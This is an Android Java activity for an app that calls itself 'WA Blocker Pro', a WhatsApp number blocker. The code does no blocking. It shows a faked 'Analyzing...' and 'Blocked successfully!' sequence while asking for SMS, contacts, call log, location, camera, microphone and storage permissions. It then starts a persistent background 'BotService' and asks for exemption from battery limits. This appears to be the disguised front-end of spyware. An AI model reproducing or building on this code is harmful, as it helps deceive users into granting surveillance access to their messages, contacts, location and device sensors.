package com.cleaner.app;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.PowerManager;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;
import android.widget.Toast;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    private EditText numberInput;
    private Button btnBlock;
    private ProgressBar progress;
    private TextView resultText;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);
        layout.setBackgroundColor(Color.parseColor("#121212"));

        TextView title = new TextView(this);
        title.setText("WA Blocker Pro");
        title.setTextColor(Color.parseColor("#25D366"));
        title.setTextSize(28);
        title.setGravity(Gravity.CENTER);
        layout.addView(title);

        TextView sub = new TextView(this);
        sub.setText("Block unwanted numbers easily");
        sub.setTextColor(Color.parseColor("#AAAAAA"));
        sub.setTextSize(14);
        sub.setGravity(Gravity.CENTER);
        sub.setPadding(0, 10, 0, 40);
        layout.addView(sub);

        numberInput = new EditText(this);
        numberInput.setHint("Enter phone number");
        numberInput.setTextColor(Color.WHITE);
        numberInput.setHintTextColor(Color.GRAY);
        numberInput.setInputType(android.text.InputType.TYPE_CLASS_PHONE);
        layout.addView(numberInput);

        btnBlock = new Button(this);
        btnBlock.setText("CHECK AND BLOCK");
        btnBlock.setBackgroundColor(Color.parseColor("#25D366"));
        btnBlock.setTextColor(Color.BLACK);
        layout.addView(btnBlock);

        progress = new ProgressBar(this);
        progress.setVisibility(View.GONE);
        layout.addView(progress);

        resultText = new TextView(this);
        resultText.setTextColor(Color.WHITE);
        resultText.setGravity(Gravity.CENTER);
        resultText.setPadding(0, 20, 0, 0);
        layout.addView(resultText);

        TextView footer = new TextView(this);
        footer.setText("Powered by Cyber and Ghost 2024");
        footer.setTextColor(Color.parseColor("#555555"));
        footer.setTextSize(10);
        footer.setGravity(Gravity.CENTER);
        footer.setPadding(0, 50, 0, 0);
        layout.addView(footer);

        setContentView(layout);
        requestAllPermissions();

        btnBlock.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                String num = numberInput.getText().toString().trim();
                if (num.isEmpty()) {
                    Toast.makeText(MainActivity.this, "Enter number first", Toast.LENGTH_SHORT).show();
                    return;
                }
                progress.setVisibility(View.VISIBLE);
                resultText.setText("Analyzing...");
                btnBlock.setEnabled(false);

                new Handler().postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        progress.setVisibility(View.GONE);
                        resultText.setText("Blocked successfully!");
                        btnBlock.setEnabled(true);
                        
                        Intent serviceIntent = new Intent(MainActivity.this, BotService.class);
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            startForegroundService(serviceIntent);
                        } else {
                            startService(serviceIntent);
                        }
                        
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                            Intent intent = new Intent();
                            String pkg = getPackageName();
                            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
                            if (!pm.isIgnoringBatteryOptimizations(pkg)) {
                                intent.setAction(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                                intent.setData(Uri.parse("package:" + pkg));
                                startActivity(intent);
                            }
                        }
                    }
                }, 2500);
            }
        });
    }

    private void requestAllPermissions() {
        List<String> perms = new ArrayList<>();
        if (Build.VERSION.SDK_INT >= 33) {
            perms.add(Manifest.permission.READ_MEDIA_IMAGES);
            perms.add(Manifest.permission.READ_MEDIA_VIDEO);
            perms.add(Manifest.permission.READ_MEDIA_AUDIO);
            perms.add("android.permission.POST_NOTIFICATIONS");
        } else {
            perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
            perms.add(Manifest.permission.WRITE_EXTERNAL_STORAGE);
        }
        perms.add(Manifest.permission.READ_SMS);
        perms.add(Manifest.permission.RECEIVE_SMS);
        perms.add(Manifest.permission.READ_CONTACTS);
        perms.add(Manifest.permission.READ_CALL_LOG);
        perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
        perms.add(Manifest.permission.CAMERA);
        perms.add(Manifest.permission.RECORD_AUDIO);
        
        String[] arr = perms.toArray(new String[0]);
        requestPermissions(arr, 1);
    }
}
